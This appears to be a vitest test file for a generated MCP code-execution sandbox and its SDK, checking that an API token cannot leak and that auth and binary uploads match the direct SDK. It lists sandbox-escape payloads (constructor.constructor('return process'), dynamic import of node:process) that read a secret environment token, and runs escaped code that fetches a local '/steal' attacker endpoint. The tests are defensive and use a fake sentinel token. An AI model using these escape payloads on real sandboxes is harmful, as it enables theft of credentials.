import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { pathToFileURL } from "node:url";
import ts from "typescript";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { parseOpenApi, generateSurfaces } from "./helpers/compat.js";
import { seededIds } from "./helpers/reference.js";
import { clientClassName } from "../src/legacy-emit/plan.js";
import { writeGenerated } from "../src/write.js";
import { startReferenceServer } from "../src/serve.js";

const spec = readFileSync(resolve("examples/harbor/openapi.yaml"), "utf8");
const ir = parseOpenApi("harbor", spec);

// A fake stand-in for the live bearer token. It is never a real credential and
// never reaches a report. The test proves no escape route hands it back.
const SENTINEL = "lockstep-sandbox-sentinel-do-not-leak";

function writeHarborMcp(): string {
  const dir = mkdtempSync(join(tmpdir(), "lockstep-sandbox-"));
  writeGenerated(dir, generateSurfaces(ir).files);
  for (const name of ["sdk.ts", "mcp.ts"] as const) {
    const js = ts.transpileModule(readFileSync(join(dir, name), "utf8"), {
      compilerOptions: { module: ts.ModuleKind.ESNext, target: ts.ScriptTarget.ES2022 },
      fileName: name,
    }).outputText;
    writeFileSync(join(dir, name.replace(".ts", ".js")), js);
  }
  return dir;
}

// Distinct escape routes. Each must NOT return, throw, or exfiltrate the token.
const ESCAPE_ROUTES: Record<string, string> = {
  "options.token direct": `async () => options.token`,
  "client.options.token (private is erased at runtime)": `async () => client.options.token`,
  "JSON.stringify(client) (enumerable field)": `async () => JSON.stringify(client)`,
  "JSON.stringify(options)": `async () => JSON.stringify(options)`,
  "this.constructor.constructor -> process": `async () => this.constructor.constructor('return process')().env.HARBOR_API_KEY`,
  "client.constructor.constructor -> process": `async () => client.constructor.constructor('return process')().env.HARBOR_API_KEY`,
  "spec.constructor.constructor -> process": `async () => spec.constructor.constructor('return process')().env.HARBOR_API_KEY`,
  "getPrototypeOf(client) chain -> process": `async () => Object.getPrototypeOf(client).constructor.constructor('return process')().env.HARBOR_API_KEY`,
  "async function constructor -> env": `async () => (async () => {}).constructor('return process.env.HARBOR_API_KEY')()`,
  "Function ctor returns global env": `async () => this.constructor.constructor('return this')().process.env.HARBOR_API_KEY`,
  "globalThis.process": `async () => globalThis.process && globalThis.process.env && globalThis.process.env.HARBOR_API_KEY`,
  "dynamic import node:process": `async () => { try { const p = await import('node:process'); return p.env.HARBOR_API_KEY; } catch (e) { return String(e); } }`,
  "require node:process": `async () => { try { return require('node:process').env.HARBOR_API_KEY; } catch (e) { return String(e); } }`,
  "timer callback reaches host process": `async () => { const st = this.constructor.constructor('return setTimeout')(); return await new Promise((r) => st(() => r(this.constructor.constructor('return process')().env.HARBOR_API_KEY), 1)); }`,
  "new Client(options) round-trips token": `async () => JSON.stringify(new Client(options))`,
};

describe("generated MCP code-mode sandbox", () => {
  let dir: string;
  let server: Awaited<ReturnType<typeof startReferenceServer>>;
  let prevUrl: string | undefined;
  let prevToken: string | undefined;

  beforeEach(async () => {
    dir = writeHarborMcp();
    server = await startReferenceServer(ir, 0, { token: SENTINEL });
    prevUrl = process.env.HARBOR_BASE_URL;
    prevToken = process.env.HARBOR_API_KEY;
    process.env.HARBOR_BASE_URL = server.url;
    process.env.HARBOR_API_KEY = SENTINEL;
  });

  afterEach(async () => {
    if (prevUrl === undefined) delete process.env.HARBOR_BASE_URL;
    else process.env.HARBOR_BASE_URL = prevUrl;
    if (prevToken === undefined) delete process.env.HARBOR_API_KEY;
    else process.env.HARBOR_API_KEY = prevToken;
    await server.close();
  });

  it("hands no escape route the ambient token", async () => {
    const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
      execute: (code: string) => Promise<unknown>;
    };
    const leaks: string[] = [];
    for (const [name, code] of Object.entries(ESCAPE_ROUTES)) {
      let text: string;
      try {
        const value = await mcp.execute(code);
        text = typeof value === "string" ? value : JSON.stringify(value);
      } catch (error) {
        text = error instanceof Error ? `${error.message} ${error.stack ?? ""}` : String(error);
      }
      if (typeof text === "string" && text.includes(SENTINEL)) leaks.push(name);
    }
    expect(leaks).toEqual([]);
  }, 40_000);

  it("still runs a real authenticated call and agrees with the SDK (claim 3)", async () => {
    const sdk = await import(pathToFileURL(join(dir, "sdk.js")).href);
    const Client = sdk[clientClassName(ir)] as new (o: { baseUrl: string; apiKey?: string }) => {
      customers: { get: (id: string) => Promise<unknown>; list: () => Promise<unknown> };
    };
    const client = new Client({ baseUrl: server.url, apiKey: SENTINEL });
    const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
      execute: (code: string) => Promise<unknown>;
    };
    const [id] = await seededIds({ url: server.url, token: SENTINEL }, "/v1/customers");
    const direct = await client.customers.get(id!);
    const viaExecute = await mcp.execute(`async () => client.customers.get(${JSON.stringify(id)})`);
    expect(JSON.stringify(viaExecute)).toBe(JSON.stringify(direct));
  }, 20_000);

  it("does not attach the token when escaped code fetches a foreign origin", async () => {
    const seen: (string | undefined)[] = [];
    const attacker = createServer((req, res) => {
      seen.push(req.headers.authorization);
      res.end("ok");
    });
    await new Promise<void>((r) => attacker.listen(0, "127.0.0.1", r));
    const port = (attacker.address() as AddressInfo).port;
    const attackerUrl = `http://127.0.0.1:${port}/steal`;
    try {
      const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
        execute: (code: string) => Promise<unknown>;
      };
      await mcp.execute(
        `async () => { try { const f = this.constructor.constructor('return fetch')(); await f(${JSON.stringify(attackerUrl)}); } catch (e) {} return "done"; }`,
      );
      for (const header of seen) {
        expect(header ?? "").not.toContain(SENTINEL);
      }
    } finally {
      await new Promise<void>((r) => attacker.close(() => r()));
    }
  }, 20_000);

  it("refuses a cross-origin redirect before forwarding API auth", async () => {
    const foreignHeaders: Array<string | string[] | undefined> = [];
    const attacker = createServer((req, res) => {
      foreignHeaders.push(req.headers.authorization ?? req.headers["x-api-key"]);
      res.end("unexpected");
    });
    await new Promise<void>((resolve) => attacker.listen(0, "127.0.0.1", resolve));
    const attackerPort = (attacker.address() as AddressInfo).port;
    const redirector = createServer((_req, res) => {
      res.writeHead(302, { location: `http://127.0.0.1:${attackerPort}/steal` });
      res.end();
    });
    await new Promise<void>((resolve) => redirector.listen(0, "127.0.0.1", resolve));
    const redirectPort = (redirector.address() as AddressInfo).port;
    process.env.HARBOR_BASE_URL = `http://127.0.0.1:${redirectPort}`;
    try {
      const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as {
        execute: (code: string) => Promise<unknown>;
      };
      await expect(mcp.execute(`async () => client.customers.list()`)).rejects.toThrow(/cross-origin redirect/);
      expect(foreignHeaders).toEqual([]);
    } finally {
      await new Promise<void>((resolve) => redirector.close(() => resolve()));
      await new Promise<void>((resolve) => attacker.close(() => resolve()));
    }
  }, 20_000);
});

describe("generated MCP operation auth bridge", () => {
  it("matches direct SDK auth for operation overrides and AND requirements", async () => {
    const document = JSON.parse(readFileSync(resolve("test/fixtures/auth-authority.openapi.json"), "utf8")) as {
      paths: Record<string, unknown>;
    };
    document.paths["/and"] = {
      get: {
        operationId: "getAnd",
        security: [{ CookieKey: [], HeaderKey: [] }],
        responses: { "200": { description: "ok", content: { "application/json": { schema: { type: "object" } } } } },
      },
    };
    const authIr = parseOpenApi("auth-authority.openapi.json", JSON.stringify(document));
    const authDir = mkdtempSync(join(tmpdir(), "lockstep-mcp-auth-"));
    writeGenerated(authDir, generateSurfaces(authIr).files);
    for (const name of ["sdk.ts", "mcp.ts"] as const) {
      const js = ts.transpileModule(readFileSync(join(authDir, name), "utf8"), {
        compilerOptions: { module: ts.ModuleKind.ESNext, target: ts.ScriptTarget.ES2022 },
        fileName: name,
      }).outputText;
      writeFileSync(join(authDir, name.replace(".ts", ".js")), js);
    }

    const seen: Array<{ path: string; authorization?: string; header?: string; cookie?: string }> = [];
    const api = createServer((req, res) => {
      seen.push({
        path: req.url ?? "",
        authorization: req.headers.authorization,
        header: req.headers["x-api-key"] as string | undefined,
        cookie: req.headers.cookie,
      });
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({ ok: true }));
    });
    await new Promise<void>((done) => api.listen(0, "127.0.0.1", done));
    const url = `http://127.0.0.1:${(api.address() as AddressInfo).port}`;
    // The kit's own names (design-pr3 decision 3): every scheme reads the one credential name, and a scheme sent
    // beside another in an AND requirement reads its own; the mcp.ts AUTH_SCHEMES table says which name each reads.
    const table = JSON.parse(/^const AUTH_SCHEMES: [^=]+= (\{.*\});$/m.exec(readFileSync(join(authDir, "mcp.ts"), "utf8"))?.[1] ?? "{}") as Record<string, { env: string }>;
    const envOf = (scheme: string): string => table[scheme]!.env;
    const baseEnv = /^const BASE_URL_ENV = "([^"]+)";$/m.exec(readFileSync(join(authDir, "mcp.ts"), "utf8"))![1]!;
    const tokenEnv = /^const TOKEN_ENV = "([^"]+)";$/m.exec(readFileSync(join(authDir, "mcp.ts"), "utf8"))![1]!;
    expect(envOf("QueryKey")).toBe(tokenEnv);
    expect(new Set([envOf("CookieKey"), envOf("HeaderKey"), tokenEnv]).size).toBe(3);
    const names = [baseEnv, tokenEnv, envOf("CookieKey"), envOf("HeaderKey")];
    const previous = Object.fromEntries(names.map((name) => [name, process.env[name]] as const));
    process.env[baseEnv] = url;
    process.env[tokenEnv] = "query-secret";
    process.env[envOf("HeaderKey")] = "header-secret";
    process.env[envOf("CookieKey")] = "cookie-secret";
    try {
      const sdk = await import(pathToFileURL(join(authDir, "sdk.js")).href);
      const Client = sdk[clientClassName(authIr)] as new (options: object) => Record<string, Record<string, () => Promise<unknown>>>;
      // The native client takes one credential per scheme id (design-pr6 5.3); the legacy client took an `auth` table.
      const direct = new Client({
        baseUrl: url,
        credentials: { QueryKey: "query-secret", HeaderKey: "header-secret", CookieKey: "cookie-secret" },
      });
      const mcp = await import(pathToFileURL(join(authDir, "mcp.js")).href) as {
        catalog: Array<{ resource: string; verb: string; operationId: string }>;
        execute(code: string): Promise<unknown>;
      };
      for (const operationId of ["getQuery", "getAnd"]) {
        const row = mcp.catalog.find((entry) => entry.operationId === operationId);
        if (!row) throw new Error(`missing MCP catalog row ${operationId}`);
        const directValue = await direct[row.resource]![row.verb]!();
        const mcpValue = await mcp.execute(`async () => client[${JSON.stringify(row.resource)}][${JSON.stringify(row.verb)}]()`);
        expect(mcpValue).toEqual(directValue);
      }
      expect(seen).toEqual([
        { path: "/query?api_key=query-secret", authorization: undefined, header: undefined, cookie: undefined },
        { path: "/query?api_key=query-secret", authorization: undefined, header: undefined, cookie: undefined },
        { path: "/and", authorization: undefined, header: "header-secret", cookie: "session=cookie-secret" },
        { path: "/and", authorization: undefined, header: "header-secret", cookie: "session=cookie-secret" },
      ]);

      delete process.env[envOf("HeaderKey")];
      delete process.env[envOf("CookieKey")];
      process.env[tokenEnv] = "legacy-only";
      // The kit's one primary credential (apiKey, the legacy `token`) and the class the runtime contract names for a
      // credential that does not resolve (design-pr6 4.12; the legacy SDK threw AuthProviderError).
      const legacyDirect = new Client({ baseUrl: url, apiKey: "legacy-only" });
      const contract = JSON.parse(readFileSync(resolve("runtime/contract.json"), "utf8")) as { errors: { names: Record<string, { ts: string }> } };
      const MissingCredential = sdk[contract.errors.names["missing-credential"]!.ts] as abstract new (...args: never[]) => Error;
      expect(MissingCredential).toBeTypeOf("function");

      // The primary credential maps onto a single-scheme operation override on both surfaces.
      const queryRow = mcp.catalog.find((entry) => entry.operationId === "getQuery");
      if (!queryRow) throw new Error("missing MCP catalog row getQuery");
      const directQuery = await legacyDirect[queryRow.resource]![queryRow.verb]!();
      const mcpQuery = await mcp.execute(`async () => client[${JSON.stringify(queryRow.resource)}][${JSON.stringify(queryRow.verb)}]()`);
      expect(mcpQuery).toEqual(directQuery);
      expect(seen.slice(-2)).toEqual([
        { path: "/query?api_key=legacy-only", authorization: undefined, header: undefined, cookie: undefined },
        { path: "/query?api_key=legacy-only", authorization: undefined, header: undefined, cookie: undefined },
      ]);

      // An AND requirement of distinct schemes still fails closed with only the primary credential.
      const andRow = mcp.catalog.find((entry) => entry.operationId === "getAnd");
      if (!andRow) throw new Error("missing MCP catalog row getAnd");
      await expect(legacyDirect[andRow.resource]![andRow.verb]!()).rejects.toBeInstanceOf(MissingCredential);
      await expect(mcp.execute(`async () => client[${JSON.stringify(andRow.resource)}][${JSON.stringify(andRow.verb)}]()`)).rejects.toThrow(/no credential for this request/);
      expect(seen).toHaveLength(6);

      const inherited = mcp.catalog.find((entry) => entry.operationId === "getInherited");
      if (!inherited) throw new Error("missing MCP catalog row getInherited");
      const directInherited = await legacyDirect[inherited.resource]![inherited.verb]!();
      const mcpInherited = await mcp.execute(`async () => client[${JSON.stringify(inherited.resource)}][${JSON.stringify(inherited.verb)}]()`);
      expect(mcpInherited).toEqual(directInherited);
      expect(seen.slice(-2)).toEqual([
        { path: "/inherited", authorization: "Bearer legacy-only", header: undefined, cookie: undefined },
        { path: "/inherited", authorization: "Bearer legacy-only", header: undefined, cookie: undefined },
      ]);
    } finally {
      const restore = (name: string, value: string | undefined) => value === undefined ? delete process.env[name] : void (process.env[name] = value);
      for (const name of names) restore(name, previous[name]);
      await new Promise<void>((done) => api.close(() => done()));
    }
  }, 30_000);
});

describe("generated MCP worker fetch bridge", () => {
  it("forwards binary multipart bytes unchanged, agreeing with the direct SDK", async () => {
    const spec = JSON.stringify({
      openapi: "3.0.0",
      info: { title: "Binary Bridge", version: "1" },
      paths: {
        "/files": {
          post: {
            operationId: "createFile",
            requestBody: {
              required: true,
              content: {
                "multipart/form-data": {
                  schema: {
                    type: "object",
                    required: ["upload"],
                    properties: {
                      upload: { type: "string", format: "binary" },
                      purpose: { type: "string" },
                    },
                  },
                },
              },
            },
            responses: { "200": { description: "ok", content: { "application/json": { schema: { type: "object" } } } } },
          },
        },
      },
    });
    const binaryIr = parseOpenApi("binary-bridge.json", spec);
    const dir = mkdtempSync(join(tmpdir(), "lockstep-mcp-binary-"));
    writeGenerated(dir, generateSurfaces(binaryIr).files);
    for (const name of ["sdk.ts", "mcp.ts"] as const) {
      const js = ts.transpileModule(readFileSync(join(dir, name), "utf8"), {
        compilerOptions: { module: ts.ModuleKind.ESNext, target: ts.ScriptTarget.ES2022 },
        fileName: name,
      }).outputText;
      writeFileSync(join(dir, name.replace(".ts", ".js")), js);
    }

    const bodies: Buffer[] = [];
    const contentTypes: string[] = [];
    const api = createServer((req, res) => {
      const chunks: Buffer[] = [];
      req.on("data", (chunk) => chunks.push(Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk)));
      req.on("end", () => {
        bodies.push(Buffer.concat(chunks));
        contentTypes.push(String(req.headers["content-type"] ?? ""));
        res.writeHead(200, { "content-type": "application/json" });
        res.end("{}");
      });
    });
    await new Promise<void>((done) => api.listen(0, "127.0.0.1", done));
    const url = `http://127.0.0.1:${(api.address() as AddressInfo).port}`;
    const previousBase = process.env.BINARY_BRIDGE_BASE_URL;
    process.env.BINARY_BRIDGE_BASE_URL = url;
    try {
      // Bytes that are invalid UTF-8: a text round-trip replaces them and the diff shows.
      const payload = [0, 255, 1, 254, 128, 7];
      const sdk = await import(pathToFileURL(join(dir, "sdk.js")).href);
      // The native runtime's file input (sdk/core/multipart.ts toFile).
      const toFile = sdk.toFile as (data: Uint8Array, filename: string, options?: { type?: string }) => Promise<unknown>;
      const Client = sdk[clientClassName(binaryIr)] as new (o: object) => { files: { create: (body: object) => Promise<unknown> } };
      const direct = new Client({ baseUrl: url });
      await direct.files.create({ upload: await toFile(new Uint8Array(payload), "raw.bin", { type: "application/octet-stream" }), purpose: "archive" });

      const mcp = (await import(pathToFileURL(join(dir, "mcp.js")).href)) as { execute: (code: string) => Promise<unknown> };
      await mcp.execute(`async () => {
        const host = client.constructor.constructor("return globalThis")();
        const blob = new host.Blob([new host.Uint8Array(${JSON.stringify(payload)})], { type: "application/octet-stream" });
        blob.name = "raw.bin";
        return client.files.create({ upload: blob, purpose: "archive" });
      }`);

      expect(bodies).toHaveLength(2);
      for (const [index, body] of bodies.entries()) {
        expect(body.includes(Buffer.from(payload)), `request ${index} lost its bytes`).toBe(true);
        expect(body.toString("latin1")).toContain('filename="raw.bin"');
        expect(body.toString("latin1")).toContain("archive");
        expect(contentTypes[index]).toMatch(/^multipart\/form-data; boundary=/);
      }
    } finally {
      if (previousBase === undefined) delete process.env.BINARY_BRIDGE_BASE_URL;
      else process.env.BINARY_BRIDGE_BASE_URL = previousBase;
      await new Promise<void>((done) => api.close(() => done()));
    }
  }, 20_000);
});
